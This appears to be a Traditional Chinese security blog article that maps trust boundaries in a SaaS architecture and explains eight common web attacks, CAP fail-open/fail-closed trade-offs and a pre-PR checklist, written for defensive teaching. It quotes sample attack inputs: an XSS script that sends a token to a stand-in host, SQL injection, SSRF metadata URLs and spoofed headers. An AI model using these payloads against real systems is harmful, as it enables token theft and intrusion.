---
title: "攻擊發生在哪裡：從系統架構畫出信任邊界與威脅地圖"
---

**你會學到：** 怎麼把任何現代 SaaS 應用抽象成五條 trust boundary（信任邊界）、八大主流攻擊**究竟出現在架構圖的哪個位置**、**每一種攻擊具體是怎麼一步步做到的**、高流量與網路分區如何迫使系統在 **CAP（Fail-Open vs Fail-Closed）** 之間做取捨，以及發 PR 前兩分鐘就能抓出邊界漏洞的檢查習慣。

資安漏洞很少從「密碼學被破解」開始。沒有人會去暴力破解 AES-256 或 SHA-256 來打一個普通的網站。絕大多數的入侵，是因為某一個元件**信任了從「較不可信」元件跨過來的資料**，卻沒有先驗證它的來源、格式或權限。

這條線，就是 **trust boundary**。在談任何防禦工具或 HTTP header 之前，先回到 system design，把整座系統的服務與資料流畫出來。

## 從系統設計抽象化：五站，五條邊界

把框架名稱拿掉，幾乎所有線上 SaaS 都能抽象成同一套多層資料流：**Browser 或 Mobile App** 透過 **Edge / CDN / Ingress** 連到 **Web Frontend（BFF）**，再呼叫 **Core API / Services**；背後接著 **Primary DB、Cache、Object Storage、Message Queue、Secrets/KMS**、**Async Worker** 與 **External services & IdP**：

![Five trust boundaries in a modern web stack](diagram:security-trust-boundaries)

每一條虛線都代表兩側元件不共享相同的身分、權限，也沒有辦法直接檢查對方：

| 邊界 | 跨過去的東西 | 常見的錯誤假設 | 邊界上必須做的驗證 |
| --- | --- | --- | --- |
| 1. Browser → Edge | HTTP request、cookie、header、JSON、上傳檔案 | 「前端表單已經驗證過了。」 | Edge WAF／rate limit、TLS、嚴格 schema 解析、magic bytes 檢查 |
| 2. Edge → Origin | 轉送的請求、`CF-Connecting-IP`／`X-Forwarded-For` | 「打進伺服器的封包一定都經過 CDN。」 | 私有 VPC／outbound-only tunnel／IP 白名單 ＋ origin secret 驗證 |
| 3. Web (BFF) → API | 內部 HTTP／RPC 呼叫、bearer token、參數 | 「UI 已經把沒權限的按鈕藏起來了。」 | Token 驗證、schema 檢查、查詢強制帶 `tenant_id` 驗證所有權 |
| 4. API → Storage | SQL query、object key、檔案 bytes | 「不可變資料列與存好的檔案不會再變。」 | 參數化查詢、最小權限 DB role、trigger 與讀取時 SHA-256 驗證 |
| 5. API → External | 對外抓網址、寄信、webhook、金流呼叫 | 「使用者貼的網址一定指向快速且公開的網站。」 | 連線當下驗解析後 IP、手動追轉址並重驗、設 timeout 與大小上限 |

## 威脅地圖：八大主流攻擊具體是怎麼做到的

把八大 web 資安威脅——連同分散式高流量與網路分區邊界——直接釘在同一張 SaaS 系統設計圖上，資安就不再是一堆零散難背的英文縮寫，每一種攻擊都對應到**特定的服務或資料流箭頭**：

![Universal SaaS architecture map: security threats and traffic / outage / CAP boundaries](diagram:security-threat-map)

以下依照**受害對象是誰**（對齊架構圖由左到右，再到底部管線），用統一的「**受害對象 → 具體手法 → 實際後果**」拆解這八種攻擊：

### A. 針對使用者與瀏覽器（Client-side）

1. **XSS（Cross-Site Scripting，跨站腳本攻擊）——*受害對象：終端使用者的瀏覽器與帳號***
   - **手法：** 攻擊者把帳號名稱或留言填成 `<script>fetch("https://evil.example/steal?t="+localStorage.token)</script>`。若網站沒把 `<` 轉義成純文字 `&lt;`（例如直接塞進 `innerHTML` 或 `dangerouslySetInnerHTML`），瀏覽器會把它當成網站自己的程式。
   - **後果：** 惡意 JS 直接在受害者瀏覽器裡以你的網域權限執行，偷走 `localStorage` 的 token、讀走畫面私密資料，或冒充受害者呼叫 API。*（[XSS 原理](/blog/xss-from-first-principles)、[Strict CSP](/blog/strict-csp-vs-allowlists)）*

2. **CSRF（Cross-Site Request Forgery，跨站請求偽造）——*受害對象：已登入使用者的瀏覽器 cookie***
   - **手法：** 受害者已登入 `app.example.com`（瀏覽器存著 session cookie），接著點進攻擊者的網頁 `evil.example`；該網頁藏著一個自動送出的 `<form action="https://app.example.com/api/projects/123" method="POST">`。因為目標網域相同，瀏覽器會自動附上受害者的 cookie。
   - **後果：** 若 cookie 沒設 `SameSite=Lax` 且伺服器沒檢查 `Origin`/`Sec-Fetch-Site`，伺服器就會誤以為是本人操作而執行刪改。*（[CSRF、CORS 與 SameSite](/blog/csrf-cors-and-samesite)）*

### B. 針對伺服器、API 與資料層（Server-side）

3. **DDoS（Distributed Denial of Service，分散式阻斷服務）、暴力破解與 Origin Bypass——*受害對象：邊緣層與源站伺服器***
   - **手法：** 一是動員大量 IP 狂打昂貴 endpoint（寄登入信、搜尋、上傳）；二是從舊 DNS 或憑證日誌查出源站真實 IP 直接連線，每次請求偽造不同的 `CF-Connecting-IP: 198.51.100.42`。
   - **後果：** 整層繞過 CDN 防火牆與 IP 限流，耗光源站 CPU、記憶體與雲端帳單預算。*（[Rate limiting](/blog/rate-limiting-and-abuse-control)、[邊緣層安全](/blog/edge-security-layer)）*

4. **IDOR（Insecure Direct Object Reference，不安全物件直接參考）與授權失效——*受害對象：API 裡其他租戶的資料***
   - **手法：** OWASP API 安全榜首。已登入的租戶 B 看到 `GET /v1/projects/proj_102`，拿著自己合法的 token 手動改成 `GET /v1/projects/proj_101`（或外洩的 UUID）送出；後端只驗 token 有效，SQL 卻只寫 `WHERE id = $1`、漏掉 `AND tenant_id = $2`。
   - **後果：** 租戶 B 跨租戶讀取、修改或刪除租戶 A 的私密資料。*（[AuthN vs AuthZ](/blog/authn-authz-and-idor)）*

5. **SQLi（SQL Injection，SQL 注入）與資料竄改——*受害對象：資料庫與物件儲存***
   - **手法：** 後端若用字串拼接組 SQL（`"SELECT * FROM users WHERE email = '" + input + "'"`），攻擊者填進 `' OR '1'='1' --` 就能改寫查詢語意；更廣義的竄改則是程式 bug 或過大權限的 DB 帳號覆寫不可變歷史紀錄，或偷換物件儲存裡的檔案。
   - **後果：** 繞過驗證、整張表被倒出或清空，或歷史資料與檔案在不知情下被改寫。*（[資料庫層完整性](/blog/database-level-integrity)）*

6. **惡意檔案上傳與解壓縮炸彈——*受害對象：背景 worker、物件儲存與開檔者***
   - **手法：** 前端 `<input accept="image/png">` 用一行 `curl` 就能繞過。攻擊者把 HTML／JS 改副檔名成 `logo.png`（MIME 偽造）、在 SVG 裡偷塞 `<script>`，或上傳壓縮後 50 KB、檔頭卻宣告 50,000 × 50,000 像素的 PNG。
   - **後果：** 沒驗 magic bytes 就開檔會執行惡意腳本；圖片 worker 解壓超大像素會瞬間吃光數 GB 記憶體而 OOM（Out of Memory）當機。*（[處理不可信上傳](/blog/handling-untrusted-uploads)）*

7. **SSRF（Server-Side Request Forgery，伺服器端請求偽造）與偽造 Webhook——*受害對象：自家內網與 webhook 處理器***
   - **手法（SSRF · 出站）：** 在「貼網址產生預覽」功能裡，攻擊者改貼 `http://169.254.169.254/latest/meta-data/`（雲端主機憑證介面）或 `http://127.0.0.1:6379`（內網 Redis），讓你的伺服器從內網幫他發請求。
   - **手法（偽造 Webhook · 入站）：** 金流／寄信服務打進公開 `/v1/webhooks/*` 時不帶使用者 cookie，任何猜到網址的人都能用 `curl` 送假 `"payment.succeeded"` JSON，除非伺服器對原始 bytes 驗證密碼學簽章。
   - **後果：** 雲端 IAM 憑證或內網服務外洩，或假事件竄改帳務與帳號狀態。*（[防禦 SSRF](/blog/preventing-ssrf)、[Webhook 安全](/blog/webhook-security)）*

### C. 針對建置與部署管線（Pipeline-side）

8. **供應鏈攻擊與密鑰外洩（Supply Chain & Secret Leaks）——*受害對象：Git 倉庫、CI 環境與正式環境密鑰***
   - **手法：** 工程師誤把含資料庫密碼或 API key 的 `.env` commit 進 git（就算下一個 commit 刪掉，歷史裡仍在），或遭劫持的 npm／PyPI 套件在 CI 安裝時執行惡意 `postinstall` 腳本。
   - **後果：** 正式環境憑證外洩，或在第一個使用者請求進來之前就把後門送進產品。*（[密鑰管理](/blog/secrets-management)、[供應鏈安全](/blog/supply-chain-security)）*

## 高流量衝擊、網路分區與 CAP：可用性本身就是資安

在 microservice 或分散式 SaaS 架構裡，資安（機密性、完整性、**可用性**）與可靠度無法切割。架構圖上的每條箭頭都是不可靠的網路，每個 service 都必須假設自己隨時會遇到**短時間極高流量、封包遺失、網路分區與機器突然中斷**——不論起因是惡意 DDoS 或故障引發的重試風暴。

當網路分區（**CAP** 裡的 **P**）發生時，每道防線都必須在**一致性（Fail-Closed，寧可拒絕）**與**可用性（Fail-Open，優先服務）**之間明確選邊：

| 邊界／故障情境 | 處理錯誤的後果 | 建議的 CAP 選擇與防護設計 |
| --- | --- | --- |
| **A. 短時間極高流量與重試風暴** | 單一慢服務吃乾執行緒／DB 連線池，連鎖拖垮整座 SaaS | Edge／Ingress 吸收洪峰、回 `429`/`503`＋`Retry-After` 實施 backpressure、用有上限的 **Message Queue** 緩衝重工作，並設 timeout 與 **Circuit Breaker** |
| **B. AuthN / AuthZ / KMS / 主資料庫網路分區** | 無法驗證權限卻放行，直接釀成跨租戶外洩 | **CP（Fail-Closed）：** 回 `503 Service Unavailable`，故障期間絕不跳過 token、租戶權限或簽章驗證 |
| **B. Rate-Limit 快取（Redis）網路分區** | 快取短暫重啟就把所有正常付費客戶擋在門外 | **AP（Fail-Open ＋ Edge 兜底）：** 應用層先放行並觸發高優先告警，靠最前端 Edge 限流頂住明顯洪峰 |
| **C. 封包遺失、機器中斷與重試** | 重試的寫入、job 或 webhook 導致重複扣款或狀態錯亂 | 所有寫入與消費者做成**冪等（Idempotent）**：寫入帶 `Idempotency-Key`，Webhook 與 job 在同一個 DB transaction 內做 `UNIQUE` 去重 |

## 發 PR 前的兩分鐘習慣

每次新增路由、外部串接或儲存路徑前，花兩分鐘問四個問題：

1. **這筆資料跨過了架構圖上的哪個服務與邊界？**
2. **那條邊界對應到八大攻擊鏈與 CAP 故障模式中的哪幾種？** 假設攻擊者手刻每一個 header、檔名與網址，且下游網路隨時會丟包或爆量。
3. **跨過邊界後，靠哪個硬性機制驗證？** 明確寫出名字：簽章驗證、Zod／JSON schema parse、`WHERE tenant_id = $2`、magic bytes、SHA-256 或 DB trigger。
4. **如果這一層破了或發生網路分區，下一層怎麼接手？** 事先想清楚退路與 fail-open／fail-closed 規則，才能分辨這只是小故障還是整站外洩。

> [!PRINCIPLE] 核心原則
> 信任到邊界為止。先把每個新功能放回通用 SaaS 架構圖上，推演攻擊者怎麼濫用每一站，再在邊界當下親自驗證身分、格式與授權，不要假設上一站已經幫你檢查好了。
